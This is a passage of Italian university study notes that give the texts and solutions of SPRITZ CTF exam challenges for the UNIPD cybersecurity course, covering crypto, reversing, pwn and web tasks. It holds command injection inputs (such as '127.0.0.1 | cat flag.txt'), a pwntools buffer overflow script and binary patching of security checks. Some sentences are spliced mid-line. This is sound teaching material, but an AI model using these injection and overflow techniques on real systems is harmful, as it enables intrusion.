- Sappiamo che *x1 \< 731*, quindi possiamo fare in modo che *x2* sia *x + 731* e *x3* sia *731 \* 2*, in modo che *f(x1)* sia sempre uguale a *x1*, *f(x2)* sia sempre uguale a *x1* e *x3* sia sempre 0, quindi *f(x1 + x2)* sia uguale a x1.
- Durante il bruteforcing possiamo sfruttare il fatto che conosciamo parte del testo cifrato perché il

```
formato del flag è noto; se durante il bruteforce troviamo una stringa che contiene spritzCTF{
```

sappiamo che abbiamo ottenuto il flag *if \_\_name\_\_ == "\_\_main\_\_":* *with open("message.txt", "r") as file:* *cipher = file.read()* *for x in range(128):* *decoded = mixer(cipher, x, x + 731, 731 + 731)* *if "spritzCTF{" in decoded:* *print(f"found key: {x}")* *print(decoded)* *break* *else:* *print("key not found :(“)*

3) BB: Testo e Soluzione

Testo

*We retrieved an important message. However, we cannot understand the language used ... can you help* *us?*

*In the writeup, explain carefully why and how we can break the algorithm.*

*The flag is in spritzCTF{} format.*

Anche qui viene dato un file *message.txt* apparentemente senza senso.

Il file *students.py* che loro danno contiene il seguente codice: *import numpy as np* *def keygen():* \# https://numpy.org/doc/stable/reference/random/generated/numpy.random.randn.html *key = int(np.abs(np.random.randn(1))\[0\] \* 1000)* \# np.random.randn(1) returns a 1x1 array \#np.abs() returns the absolute value of the array, taking a random \#number from the array and multiplying it by 1000 *print(key)* *return key*

Soluzione

- message.txt sembra ancora una volta spazzatura casuale, quindi probabilmente si tratta di un'altra sfida basata su XOR.
- Il file students.py fornito conferma la nostra idea.
- È solo un fantasioso algoritmo basato su XOR che utilizza *numpy*.
- La funzione *mixer* utilizza l'argomento *key* come seme per *rng* di *numpy*.
- Possiamo sfruttare il fatto di conoscere il formato del flag per forzare automaticamente la chiave.
- Un problema con il *keygen* è che il suo output è teoricamente illimitato perché *np.random.randn* genera numeri casuali usando una distribuzione normale standard. Generalmente l'output è compreso tra -3 e 3, ma nulla garantisce che sia effettivamente in quell'intervallo. Infatti, c'è una probabilità dello 0,26% che la chiave usata sia al di fuori di questo intervallo.
- La funzione *keygen* utilizza *np.abs* sull'output di *randn*, in modo da dimezzare lo spazio di ricerca.
- Provando tutti gli interi tra 0 e 3500 dovremmo essere in grado di trovare la chiave se siamo fortunati (o forse se non siamo sfortunati).
- La chiave è risultata essere 107

Lo script soluzione segue: *def mixer(message, key):* *np.random.seed(key)*

```
    return "".join([chr(ord(x) ^ np.random.randint(size=1, low=50, high=100)) for x in message])
```

*with open("message.txt", "r") as file:* *cipher = file.read()* *for k in range(3500):* *decoded = mixer(cipher, k)* *if "spritzCTF" in decoded:* *print(f"found key: {k}")* *print(decoded)* *break* *else:* *print("no key found :(")* 19-01-2021 – Exam

Riferimento testi e soluzioni: https://github.com/FIUP/Cybersecurity-UNIPD/tree/main/Exams/

Composto da 4 parti: Crypto, Pwn, Rev, Web

1) Crypto

*Provide a python script that solves the puzzle contained in the script students.py. You are evaluated on the* *write-up + python script*.

Non si ha certezza di quanto contenga *student.py*, pertanto si immagina che in base alla consegna il suo contenuto (che ho messo anche su MEGA sulla base di questa osservazione) come tale sia semplicemente: *ciphertext = "yxyxxyy yxyxxxx yxyxxyx yxxyxxy yxyxyxx yxyyxyx yxxxxyy yxyxyxx yxxxyyx yyyyxy yyyyxyy* *yyxxyxy yyxyyyx yyxxxyy yyyxxyx yyyyxxy yyyxxxx yyyxyxx yyxyxxy yyxyyyy yyxyyyx yyxxxx yyxxxx yyxxxx* *yyxxxx yyxxxx yyxxxy yyyyyxy"*

Soluzione frequenza facendo una *frequency analysis*, che qui non serve. Ci sono solo tre caratteri; xx, yy, " ".

Si nota che il testo dato è un insieme di caratteri; si può pensare ad un approccio classico di capire la Invece, si può pensare di risolvere il tutto come una vecchia challenge, nello specifico Ultraencoded, che considera una serie di input quasi uguali tra di loro, cioè ZEROONE, ZEROONE, etc.

Quindi, si rimpiazzano “x” ed “y” con zeri ed uni. Notiamo che le stringhe binarie sono di lunghezza diversa, nello specifico 6/7 caratteri. La cosa che hanno tutte in comune è essere stringhe binarie.

Quindi, usando la funzione *chr* che prende la posizione del carattere in Unicode e poi eseguendo la conversione in *int* considerando la base binaria (2), si ottiene la flag.

SI presenta il codice utilizzato: *ciphertext = "yxyxxyy yxyxxxx yxyxxyx yxxyxxy yxyxyxx yxyyxyx yxxxxyy yxyxyxx yxxxyyx yyyyxy yyyyxyy* *yyxxyxy yyxyyyx yyxxxyy yyyxxyx yyyyxxy yyyxxxx yyyxyxx yyxyxxy yyxyyyy yyxyyyx yyxxxx yyxxxx yyxxxx* *yyxxxx yyxxxx yyxxxy yyyyyxy"* \#We have no clue as of now, so we will try to make a frequency analysis

```
freq={}
```

*for i in ciphertext:* *if i in freq:* *freq\[i\]+=1* *else:* *freq\[i\]=1* *sorted\_list=sorted(freq.items(), key=lambda x: x\[1\], reverse=True)* *print(sorted\_list)* \#This has no purpose; infact, we can see that the frequency of x and y is almost equal \#Instead, we can think it as a ULTRAENCODED challenge, \#the one with only ZEROONE input. We're gonna try \#to use the replace() function to substitute the characters \#with 0 and 1 *ciphertext=ciphertext.replace("x","0")* *ciphertext=ciphertext.replace("y","1")* *ciphertext=ciphertext.split(" ")* \#splitting the ciphertext into a list of words *print(ciphertext)* \#printing the ciphertext as list \#Print here of the result \#1010011 1010000 1010010 1001001 1010100 1011010 1000011 \#1010100 1000110 111101 1111011 1100101 1101110 1100011 \#1110010 1111001 1110000 1110100 1101001 1101111 1101110 \#110000 110000 110000 110000 110000 110001 1111101 \#Here we can notice that some strings are 7 chars long, some are 6 chars long \#We can think of them as binary positions, so we can try to convert them \#to ASCII. Thing is, all of the characters are binary. \#We can simply convert them all to ASCII and get to the flag *for i in ciphertext:* *print(chr(int(i,2)),end="")*

```
La flag risulta: SPRITZCTF={encryption000001}
```

2) Pwning: courseEval

Viene dato un file *courseEval* binario da patchare, un flag.txt da trovare; l’esercizio è CourseEvaluation, già presente nel file

Soluzione (Presente nel file omonimo in altra sezione; eventualmente): *========SOLUZIONE TEORICA===============*

*Questa pwn si può risolvere facendo in modo che la variabile nella quale viene salvato l'input vada a* *sovrascrivere il valore della variabile che viene comparata con la stringa "UniPD\_0", questo è possibile* *perchè gli indirizzi di memoria delle variabili sono consecutivi e quella che tiene l'input al suo interno è* *precedente alla variabile che viene comparata con "UniPD\_0"* *=====SOLUZIONE CON PATCH (NON AMMESSA) ===========*

*Questa SOLUZIONE si basa sul patchare il programma originale saltando i jump degli if,* *analizzando il programma si può vedere chiaramente che al primo if il programma andrà sempre a* *terminare,* *quindi bisogna patchare per evitare che termini, in seguito bisogna patchare il secondo if per fare in modo* *che entri sempre.*

*Un'altra opzione sarebbe quella di fare in modo che la funzione questionnaire ritorni sempre il valore per* *passare il secondo if e non entrare nel primo, ho provato la seconda opzione ma risulta in seg fault* *Provando la prima opzione ho fatto in modo che saltasse il jne del secondo if, stampando così la flag*

```
SPRITZ{CPP_PWNs_Everything_173453}
```

3) Reverse: bankAcc

Il file binario consiste in un inserimento di uno username, che non viene in realtà trovato.

Usando il comando *strings*, si nota subito che in chiaro, l’utente da inserire è *"UniPD\_Student"*.

Si nota dalla lista delle funzioni qualcosa di interessante:

- Una funzione *decrypt* che letteralmente copia una serie di byte e viene chiamato dall’esterno eseguendo un confronto sui propri registri; in particolare usa *canary* che, come sappiamo, fa emergere un nuovo indirizzo ad ogni esecuzione
- Il controllo da parte di *security\_check* che chiama la funzione *ptrace* che conosciamo; potenzialmente patchabile e sovrascrivibile con delle nop. Provando a mettere una password molto lunga, viene trovato uno stack\_smashing.
- Una funzione *create\_otp*, con una chiamata alla funzione *time* e alla funzione *srand*; anche questa, per esperienza pregressa, utile da considerare e nel caso patchare
- Una funzione *checkPassword* il cui scopo è offuscare la password, eseguendo una serie di copie e paragoni in memoria. Seguendo attentamente l’ordine di dichiarazione delle variabili, si nota che queste conducono alla stringa “*gP01o3!v”*

Dando un esempio di come si vedono su Radare2 le variabili:

![Image on page 255, not described yet](images/9a94c8b687ea.webp)

Ragionando sull’ordine di comparsa e di chiamata nella funzione, visibile da IDA possiamo comporre la stringa “*P10v3go!”*, convertendo ASCII a testo.

![Image on page 255, not described yet](images/f992c44d3a6d.webp)

Dati da inserire:

UniPD\_Student

*P10v3go!*

In seguito, viene richiesto una otp, esso è creato randomizzato con il tempo e viene effettuato il mod 9999, in modo da fare un sanitize del random, questo non è rompibile, dobbiamo cercare da altre parti.

![Image on page 256, not described yet](images/273c2b461c29.webp)

Notiamo inoltre dal decompiler di IDA che la password viene vista come intera:

![Image on page 256, not described yet](images/0458842d6be1.webp)

Inserendo i dati precedenti e saltando all’indirizzo della funzione *check\_otp*, nel mio caso “0x0000000000401510” poi continuando con *c* l’esecuzione, si arriva alla flag:

![Image on page 256, not described yet](images/39c658fc57c6.webp)

![Image on page 256, not described yet](images/4ba683301b79.webp)

4) Web

*In this exercise, you need to find two inputs that allow you to reach the flag. The flag is in “clear” so we* *evaluate you based on the write-up + input that you chose. The solution that you provide must work with* *the unmodified version of the code.*

Ecco fornito di seguito il programma *points.py*: \#game instructions *print("Welcome to the CTF points dispatcher. In this game, the more you score, the higher your evaluation.")* \#current points *pnt = 0* *print(f"\\nCurrent points=\\t{pnt}")* *def level1(x):* *try:* *x = int(x)* *if x \< 10:* *score = x* *else:* *score = 1* *except:* *x\_vec = x.split("7")* *if len(x\_vec) == 2:* *try:* *x\_vec\[0\] = x\_vec\[0\]\[-1\]* *x\_vec\[1\] = x\_vec\[1\]\[0\]* *score = int(x\_vec\[0\]) + int(x\_vec\[1\])* *except:* *score = 2* *else:* *score = 8* *if score \> 10:* *return 4* *else:* *return 0* \#user input *print("\\n\\nLevel 1. To pass the level, you need to insert an input greater than 10")* *lvl1 = input("Insert you input:\\t")* \#execute level 1 *score\_lvl1 = level1(lvl1)* \#increase the points *pnt += score\_lvl1* *print(f"\\n\\nYou score=\\t{score\_lvl1}\\ttotal points=\\t{pnt}")* *print("\\n\\nLevel 2. To pass the level, write SPRITZ")* *lvl2 = input("Insert you input:\\t")* *def level2(x):* \#sanitization *x = x.replace("RI", "")* *if x == "SPRITZ":* *return 4* *else:* *print("Wait, what? I think you forgot something ...")* *return 0* *score\_lvl2 = level2(lvl2)* \#increase the points *pnt += score\_lvl2* *print(f"\\n\\nYou score=\\t{score\_lvl2}\\ttotal points=\\t{pnt}")* *if pnt != 8:* *print("\\n\\nYou lost. To get the flag, you need to have 8 points.")* *else:* *print("\\n\\nCOngr4t5!!! SPRITZCTF={webgame202001}")*

Soluzione

In questa challenge va compresa pezzo per pezzo la logica del programma inserendo gli input giusti.

1) Nel primo livello, avviene una sanitizzazione dell’input (conversione ad intero) e vengono eseguiti dei controlli, assegnando il punteggio. Se uno prova ad inserire una stringa normale oppure un numero, il punteggio rimane sempre 0.

Più interessante il ramo eccezione, che esegue uno split nel caso in cui la lunghezza della lista sia 2 ma che abbia “7” come carattere mediano, tra:

- L’ultimo elemento del primo elemento della lista
- Il primo elemento del secondo elemento della lista

I rami except ed else sono inutili

- Inserendo una stringa che ha 7 come elemento mediano e che può essere spezzata in due parti composta da interi e caratteri, passiamo il primo livello con 4 punti

2) Il secondo livello esegue un’altra sanitizzazione della stringa, rimpiazzando banalmente RI con “”, tale che se la stringa sia uguale dopo la sanitizzazione a SPRITZ, allora otteniamo altri 4 punti.

- Basterà quindi inserire una stringa del tipo *SPRRIITZ,* che ha RI nel mezzo e poi fa rimanere RI na volta fatta la sanitizzazione

```
Flag: COngr4t5!!! SPRITZCTF={webgame202001}
```

02-01-2021: Exam

In questo esame sono presenti 5 challenge; ancora una volta, i riferimenti per testi e soluzioni sono del link: https://github.com/FIUP/Cybersecurity-UNIPD/tree/main/Exams/

1) AfterSPRITZEncryption: Testo e Soluzione

Testo

*Try to reverse the proposed encryption algorithm to reveal the flag contained* *in the "SECRET" folder.*

Dentro la cartella SECRET detta, sta un file evidentemente con stringa criptata come segue:

*SRPIWS\_AVF\>relarzytkmn4\<3671~*

Il codice che danno loro, dopo un po’ di prove, è il seguente: *plaintext = "here\_the\_message\_with\_the\_flag"* *key = 'password'* *import random* *import datetime* *def some\_fancy\_struggling\_function(n):* *if n\<=0:* *raise Exception("Incorrect input")* *elif n==1:* *return 0* *elif n==2:* *return 1* *else:*

```
        return (some_fancy_struggling_function(n-1) + some_fancy_struggling_function(n-2))
```

*def hello\_world(a, b, c):* *for \_ in range(c):* *a = a ^ b* *return a* *def most\_secure\_encryption\_of\_the\_world(plaintext, key):* *year = datetime.date.today().year \#Get the current year* *w = len(key) \#length of the key* *plaintext\_not\_so\_plain = \[ord(x) for x in (plaintext)\] \#Convert the plaintext to a list of ASCII values* *definitely\_not\_a\_plain\_text = \[\]* *for i, x in enumerate(plaintext\_not\_so\_plain):* *idx = i % len(key) \#Get the index of the key* *definitely\_not\_a\_plain\_text.append(chr(hello\_world(x, w, idx))) \#Apply the encryption algorithm* *return definitely\_not\_a\_plain\_text* \#execute the algorithm *ciphertext = most\_secure\_encryption\_of\_the\_world(plaintext, key)* \#save the message *with open('./enc\_message.txt', 'w') as file:* *file.writelines(ciphertext)*

L’algoritmo *most\_secure\_encryption\_of\_the\_world* non fa assolutamente nulla; letteralmente, restituisce la stessa stringa di input, considerando che:

- Prendo la lunghezza della chiave
- Itero nel plain text
- L’indice modulo lunghezza della chiave è sempre lo stesso
- Ritorno il plain text

Noto, banalmente, che serve inserire un campo password; prendendo il contenuto del file binario e inserendo la password “spritz” recupero la flag:

```
SPRITZ_CTF={encryption753451}
```

2) Collision: Testo e Soluzione

*You are given the following game.*

*Try to decrypt the message contained in the "ciphertext" variable.*

*To do so, you must use the "decrypt" function.*

*You are free to modify the code as you wish.*

*We do not accept brute-forces approaches.*

*N.B. The solution that you provide must work with the unmodified version.*

Lo script *game.py* contiene il codice da analizzare: *import random* *import datetime* \#decrypt the following *ciphertext = "ZSUASRZDTF?~jesj\_flkojqkjfy5?;5u0y"* *def XOR(text, seed):* \#set the seed to allow reproducibility *random.seed(seed)*

```
    return ''.join([chr(ord(x)^random.randint(0,10)) for x in text])
```

*def h(x, y = 123):* *z = x* *while z \>= y:* *z = z - y* *return z* *def encrypt(text):* *year = datetime.date.today().year* *cipher = XOR(text, h(year))* *return cipher* *def decrypt(text, seed):* *if seed \<=10000:* *raise Exception(f"Not so easy! The value {seed} cannot be accepted")* *plaintext = XOR(text, h(seed))* *return plaintext*

Soluzione

Notiamo che l’algoritmo è composto da:

- Una funzione di XOR che setta un seme casuale e che esegue la xor tra l’x-esimo carattere del testo - Una funzione di hash con valore fisso 123, in cui zz= xx e finché zz≥ yy allora sottrae yy da zz e un numero casuale tra 0 e 10
- Una funzione di crittazione che prende l’anno della data attuale e usa la funzione di hash nello xor del testo e l’anno corrente, crittando correttamente
- Una funzione di decrittazione, che considera che se si ha un seme \<= 10000, lancia un’eccezione, altrimenti esegue lo XOR tra test e hash basata sul seme yy= "vvvvvvvvvvvv" e ssssssss, si ottiene sempre la stringa: *\\UUE\[U\\@SC6}bgwh^ohcfhujkl\|27:0s5p*

Si può notare che, chiamando la funzione *decrypt* con un valore di seme che contiene un pezzo uguale tra Questo in effetti è il nome dell’esercizio, quindi collisione (inserendo lo stesso numero nella stessa posizione, lo si deve spostare).

Cambiando la funzione di XOR inserendo *seed* si ottiene lo stesso testo; infatti, la funzione *h* è una funzione Si può notare che l’algoritmo, inserendo come numero 10016 nella chiamata *decrypt* ritorna la flag di modulo, dato che non fa altro che verificare il resto e, quando a 0, ritorna la stessa stringa. corretta, cioè:

```
SPRITZ_CTF={hash_collisions0713u5}
```

3) freezeTime

Viene dato un file binario da analizzare *freezeTime* in cui si tratta di trovare una flag.

Soluzione

I copied the original file and then cracked it so i could skip the check (PTRACE) so i could use my debugger gdb-peda by changing a jne into a je that was located inside a function called "is\_policeman\_here".

So now i can use my gdb peda to put a breakpoint before the flag is deleted by the program.

I can then read it from the stack

```
SPRITZ{Za_WaRuDo_348178}
```

4) Honey

Viene dato un file binario da analizzare *honeydex* in cui si tratta di trovare una flag.

Soluzione

I used radare ,the command iz, to look for any useful strings in the program. I found some tip about how the flag was mirrored and i found it like that.

```
}803998_ekoPWOOOOOLS_ereh_yllaniF{ZTIRPS
```

i mirrored it and i found the flag

```
SPRITZ{Finally_here_SLOOOOOWPoke_899038}
```

5) Validator

Testo

*This time the flag is in plain text and contained in the "SECRET" folder.*

*Your job is to provide an input that can read the content of the file* *'./SECRET/flag.txt'*

*You cannot modify the code / folder, i.e., you only need to find an* *input that works ...*

Da parte loro viene fornito uno script *validator.py* con il seguente contenuto: \# \# SW4gYmFzaCwgdG8gcmVhZCBhIGNvbnRlbnQsIHlvdSB1c2UgImNhdCBmaWxlbmFtZSIK \# *import os* \#get user request *cmd = input("Enter the bash command you want execute\\t")* \#chunk *cmd\_ch = cmd.split('&')* *print(cmd\_ch)* \#sanitization *if "SECRET" in cmd\_ch\[0\]:* *raise Exception("Permission denied. You cannot access the folder.")* \#execute the command *for c in cmd\_ch:* *os.system(cmd)* \#str="Some string" \#printf '%s\\n' "\$str" \| awk '{ print toupper(\$0) }'

Soluzione

Il codice è letteralmente un input in cui inseriamo da bash una serie di comandi divisi da & (cioè, quando inseriamo &, esegue uno *split* dei singoli comandi).

Si nota che viene lanciata un’eccezione nel momento in cui il primo comando è SECRET.

A seconda di quanti comandi vengono immessi, un ciclo li esegue tutti singolarmente.

Inserendo un qualsiasi segno “\\”, viene raddoppiato in “\\\\”.

Basterà inserire un escape dei caratteri:

- In Windows dir&”SECRET/flag.txt”
- In Linux ls&”SECRET/flag.txt”

```
Flag  CTF_flag{injection_is_nice6781185}
```

22/02/2022: Exam

1) Exercise 1: Testo e Soluzione

Testo

*Reverse the encryption "enc" algorithm by defining a function "dec" that, given a message:* *message = dec(enc(message))*

*Then, you can obtain the flag by printing the outcome of dec(flag\_cipher)*

Il file *student.py* contiene il seguente testo: *import random* *flag\_cipher = "ye}GTE{tkspu~1"* *def enc(x):* *x = x\[-2:\] + x\[:-2\]* *x = ''.join(\[chr(ord(c) + (i % 3))for i, c in enumerate(x)\])* *x = ''.join(\[x\[len(x) - i - 1\] for i in range(len(x))\])* *return x*

Soluzione

Eseguiamo una crittoanalisi del codice:

- Il primo pezzo concatena due pezzi di *x*, in particolare:
- Il primo blocco è dal secondo degli ultimi caratteri (-2) fino alla fine
- Il secondo blocco è dall’inizio fino al secondo degli ultimi caratteri (-2)
- Il secondo pezzo fa una join tra il carattere attuale e i%3; ciò significa che aggiungiamo ogni due caratteri
- Il terzo pezzo inverte la stringa iterando al contrario

La cosa più semplice da fare è letteralmente invertire il codice; infatti, usando l’inversione diretta, avremo già la stringa con tutti gli indici in posizione e, iterando al contrario e prendendo ogni due caratteri, avremo esattamente, dato che il secondo pezzo esegue sempre la stessa cosa, la stringa di partenza. Infatti, usando: *def dec(x):* *x = ''.join(\[x\[len(x) - i - 1\] for i in range(len(x))\])* *x = ''.join(\[chr(ord(c) - (i % 3)) for i, c in enumerate(x)\])* *x = x\[-2:\] + x\[:-2\]* *return x*

E poi con: print(dec(flag\_cipher))

```
Ecco la flag: ex1}spritzCTF{
```

2) Exercise 2: Testo e Soluzione

Testo

*Provide the three input that allows you to reach the flag of the UNMODIFIED code.*

*In this exercise, you are free to modify the code as you wish, but* *the input that you provide in the write-up must work on the original exercise version.*

*In the write-up, explain how you came up with those numbers.*

Si ha un file *lvl1.txt* vuoto ed un file *students.py* allegato, che contiene questo codice: *lvl1 = 0* *def leru():* *global lvl1* *lvl1+=1* *x1 = input("What do you wanna do?\\t")* *eval(x1)* *x1 = input("What do you wanna do?\\t")* *print(eval(x1))* *with open("lvl1.txt", "r") as file:* *lvl2\_txt = file.read().strip()* *print("LVL2 file contains:\\t", lvl2\_txt)* *lvl2\_len = len(lvl2\_txt)* *lvl2 = False* *if lvl2\_len \> 4:* *tmp = 0* *for c in lvl2\_txt:* *tmp += ord(c)* *tmp = tmp % lvl2\_len* *if tmp == 0:* *lvl2 = True* *if lvl1 == 3 and lvl2:* *print("Flag reached: spritzCTF{python}")* *else:* *print("Wrong inputs")*

Soluzione

Consideriamo una crittoanalisi del codice:

- *Leru* crea una variabile globale che viene incrementata di 1, chiede un input e lo valuta con *eval* - La funzione *eval* considera la valutazione nel contesto di codice di variabili locali/globali e stampa - Viene aperto il file fornito *lvl1.txt* vuoto in una stringa che lo legge eseguendo *strip* (quindi, togliendo gli “a capo”, intesi come \\n)
- Successivamente, viene stampato il contenuto e presa la lunghezza; se \> 4, allora si cicla aggiungo il carattere ASCII corrispondente alla posizione attuale, si esegue il modulo; se questo è 0, allora la variabile va a True, altrimenti resta a false.

Questo significa che occorrerà chiamare almeno tre volte la funzione *leru* e le linee trovate in *lvl2* devono essere più di 4; quando questo accade, considera l’ordinale rispetto al carattere attuale e, se il contenuto 264 rimane sempre uguale (stessi caratteri), l’operazione modulo darà zero.

Quindi, basterà inserire almeno 4 caratteri dentro *lvl1* per passare la prima condizione.

Per esempio, inserendo AAAAA, la somma finale del valore ascii dei 5 caratteri (ovvero 65+65+65+65+65) sarà divisibile per la lunghezza della stringa (ovvero 5).

Chiamando la funzione almeno 3 volte e inserendo la stringa vuota, si arriva alla flag.

Nello specifico:

*What do you wanna do?* Inserire 3 volte leru() e poi inserire “” (stringa vuota) (la funzione chiama in ricorsione sé stessa; ci serve per incrementare *lvl1* di 3)

Questo fa ottenere la flag:

```
Flag reached: spritzCTF{python}
```

3) BankAcc: Testo e Soluzione

Questo differisce un poco dai precedenti omonimi:

Testo

*Can you access your bank account and get the flag?*

*The bank account must be accessed by providing ALWAYS THE SAME OTP.*

*You can patch the binary only in parts related to OTP.*

*Do not patch the binary to overcome username or password checks.*

*You MUST solve the challenge by providing valid inputs.*

*You CANNOT just jump with the debugger to any function that directly prints the flag.*

*If you think you're breaking these rules with your solution, please ask the teachers.*

Viene dato un file binario *BankAcc* allo scopo di esaminarlo e stampare la flag.

Soluzione

Per ottenere la flag ci servono 3 cose: -username -password -pin OTP l'username è UniPD\_Student\_01 ed è visibile in chiaro nel main. la password è contenuta nella funzione check\_password. Nella funzione ho notato che c’è questa coppia di righe: call \_strlen cmp rax, 8

Da qui ho intuito che la password ha 8 caratteri.

Successivamente c’è una serie di if e ognuno di loro controlla un carattere diverso nella password. Per sapere l'ordine basta vedere il valore della variabile sommata a rbp.

La codifica da ASCII a testo è come un caso precedente:

![Image on page 266, not described yet](images/8601644e01dc.webp)

Mettendo in ordine i caratteri, si scopre che la password e': *W\_SuM1t!*

Si sa che il pin, dalla consegna, rimane sempre uguale. Pertanto, ha senso togliere direttamente con dei NOP (90) i seguenti punti. La consegna stessa cita “You can patch the binary only in parts related to OTP”. Quindi: *call \_time* *mov edi, eax* *call \_srand* *call \_rand* con dei nop. infatti prima viene eseguita l'istruzione *mov eax, 0* che setta eax a zero.

Inserendo quindi i dati precedenti, scopriamo la flag:

![Image on page 266, not described yet](images/cdf1d443a310.webp)

4) GOT Sucks: Testo e Soluzione

Testo

Can you rewrite the got finale and get the flag?

Do not patch this binary.

You MUST solve the challenge by providing a valid input.

You CANNOT just jump with the debugger to any function that directly prints the flag.

If you think you're breaking these rules with your solution, please ask the teachers.

Soluzione

La challenge richiede di inserire un finale valido da riscrivere; lo stesso nome della funzione fa intuire che occorre modificare la tabella GOT.

Aprendo il programma con IDA, il main esegue dei controlli e non richiama la flag. Più utile controllare ‘very\_useless\_function' che ha la funzione di decriptare qualcosa; potrebbe condurre alla flag, direi. Eseguendo un controllo con *pattern\_create – r – pattern\_search*, si nota un offset di 136 byte, sfruttabile a pieno con uno script pwntools: *from pwn import \** *context.binary = './vuln'* *elf = context.binary* *address = p64(elf.symbols\['very\_useless\_function'\])* *p=process(context.binary.path)* *p.sendline("y")* *p.sendlineafter("it:", b'a'\*136 + address)* *print(p.recvall())*

La flag è:

```
SPRITZ{GoT_Hijacking_iS_FUn{flag}
```

Soluzione ancora più semplice (non ammessa)

Si tratta di pochi passaggi:

- b\* main
- r
- p very\_useless\_function() fa saltare direttamente alla funzione che stampa la flag

![Image on page 267, not described yet](images/605139b81e75.webp)

Esami 2020-2021

Si fa riferimento a tre esercizi presenti già nel file:

- FreezeTime
- GOT/Game of Thrones
- Honeydex

Esame 07/2022 https://github.com/Alyoninthecity/Cybersecurity2021UNIPD

1) Round: Testo e soluzione

Testo *you are given a ciphertext, and the code the attacker used to produce it.* *can you reverse the algorithm to find the plaintext?*

Viene fornito lo script Python *student.py*: *ciphertext="XuywnEHYKbny~Bfx~tsqD~f~xnruqj~hnumjwd"* *import string* *a = list(string.ascii\_letters + string.punctuation)* *def verify(msg, a):* *for c in list(msg):* *if c not in a:* *raise Exception("Invalid character")* *def encrypt(msg, k):* *verify(msg, a)* *msg = list(msg)* *for i in range(len(msg)):* *in\_ = msg\[i\]* *idx\_in = a.index(in\_)* *idx\_out = (idx\_in + k) % len(a)* *out\_ = a\[idx\_out\]* *msg\[i\] = out\_*

```
    return "".join(msg)
```

Soluzione

Eseguendo una crittoanalisi del codice, si nota che:

- Si controlla che *msg* possegga solo variabili di *a*
- Si trasforma *msg* in una lista
- Si itera per tutta la lunghezza del messaggio e:
- Si prende il valore corrente come carattere
- Lo si indicizza
- La parte vulnerabile è l’aggiunta di *k*, che viene usato come indice per recuperare il carattere crittato
- Si trova il messaggio crittato

Letteralmente, per risolvere si può chiamare la funzione *encrypt* sottraendo *k*. *ciphertext="XuywnEHYKbny~Bfx~tsqD~f~xnruqj~hnumjwd"* *print(decrypt(ciphertext, 5))* *Si usa 5 dato che la chiamata di test della funzione lo aveva*

In questo modo, spunta direttamente la flag:

```
SptrizCTF{it_was_only_a_simple_cipher}
```

Volendo riscriverla estesa, basta modificare il passaggio che segue: *def decrypt(msg, k):* *verify(msg, a)* *msg = list(msg)* *for i in range(len(msg)):* *in\_ = msg\[i\]* \# print(in\_) \# print(msg\[i\]) *idx\_in = a.index(in\_)* \# print(idx\_in) *idx\_out = (idx\_in - k) % len(a)* *out\_ = a\[idx\_out\]* *msg\[i\] = out\_*

```
    return "".join(msg)
```

2) Hackme: Testo e Soluzione

Testo

*Use the interface provided in students.py to retrieve the content of the flag.*

*Your write-up must contain an input that allows to reach the flag.*

L’interfaccia che danno nel file *students.py* è la seguente: *import os* *if \_\_name\_\_ == '\_\_main\_\_':* *print("This interface allows you to ping any destination. Try to insert 127.0.0.1")* *x = input("Insert here an IP address:\\t")* *bashCommand = f"ping -c 1 {x}"* *response = os.system(bashCommand)* *print(response)*

Soluzione

Nota: Per eseguire il programma in Windows, sarà necessario installare *sudo*. Questo è possibile in due modi:

- Usando il package manager Chocolatey Installarlo, poi usare *choco install sudo*
- Usando il Subsystem for Linux e in questo modo, usando la bash

Il flag *-c* nel codice indica che eseguiamo il ping una volta sola. Di fatto, non esegue nessuna sanitizzazione dell’input, quindi usando il pipe \| è possibile concatenare altre istruzioni.

Quindi è possibile concatenare altre istruzioni da eseguire sul terminale grazie al comando '\|', letteralmente aprendosi il contenuto della flag: *127.0.0.1 \| cat flag.txt*

```
Infatti  SpritzCTF{you_hacked_me}
```

3) Sumiti: Testo e Soluzione

Testo

*Can you get the best panino in the world and the flag?*

*You CANNOT patch the binary.*

*You MUST solve the challenge by providing valid inputs.*

*You CANNOT just jump with the debugger to any function that directly prints the flag.*

*If you think you're breaking these rules with your solution, please ask the teachers.*

Soluzione

Viene dato in particolare un file *sumiti* binario senza estensione, come al solito da analizzare senza eseguire nessuna patch. L’esecuzione chiede semplicemente di inserire un nome e poi termina.

Controllando il file con *radare2*, possiamo notare diverse cose:

- decrypt, che esegue un loop e una XOR tra variabili in memoria per decriptare la flag
- create\_panino, che chiama time, srand e controlla lo stack (canary), ritornando una divisione per 9999
- check\_sandwitch, che controlla una serie i caratteri in successione, affinché siano almeno 8 e compaia la stringa F4nTa151A

In IDA si vede subito che l’input che vogliamo è SumitiLover1234:

![Image on page 270, not described yet](images/74d08bfa786f.webp)

continuando l'esecuzione viene eseguita la funzione *check\_sandwitch* che accetta come input una stringa lunga 8 e controlla che per ogni carattere della stringa corrisponde al codice ascii.

Utilizzando in alternativa a prima la funzione chr di python e riordinando è possibile ottenere la stringa richiesta

- *print(chr(70),chr(52),chr(110),chr(84),chr(97),chr(53),chr(49),chr(65))*

*2) input : F4nTa51A*

Il file è un eseguibile PIE, pertanto è in atto una rilocazione dinamica degli indirizzi.

Viene richiesto un pin casuale che poi viene eseguito in XOR e diviso come detto sopra, usando gdb è possibile creare un breakpoint al momento dell'assegnazione alla variabile panino *mov \[rbp+var\_44\], eax*

Si deve eseguire e fallire il programma almeno una volta. Poi avremo gli indirizzo con 0x0000555555555.

Metteremo un break subito dopo la *create\_panino*, come segue:

![Image on page 271, not described yet](images/93ca8296a89d.webp)

Sul terminale quindi si inseriscano, le seguenti istruzioni (considerando di stampare “eax” perché abbiamo fatto la “mov”): *gdb sumiti* *b\* 0x0000555555555683* *r*

*SumitiLover1234*

*F4nTa51A* *print \$eax* convertire da hex in decimale *(nel mio caso è stato 0x3a0 in decimale 0928)* *c*

*Inserire il pin*

```
        quindi ottenere la flag : SPRITZ{TwO_EuRo_PleAs3}
```

![Image on page 271, not described yet](images/79e1d1f4b29d.webp)

4) Parippappa: Testo e soluzione

*Can you make the man happy and get the flag?*

*You cannot patch this binary. The challenge must be solved by providing appropriate inputs.*

*Do not modify the temp file.*

*Jumping to the flag with the debugger is NOT a valid solution.*

Viene fornito il file *vuln* binario senza estensioni da analizzare. Si segnala che questa soluzione segue quella di un esercizio con nome diverso già presente nel file, in particolare *NeedsToBeHappy*.

Soluzione

Vediamo analizzando il file che è possibile scrivere la GOT e non c’è PIE.

Il programma si basa su un attacco “write what where” dato che ci chiede di scrivere 3 input essenziali :

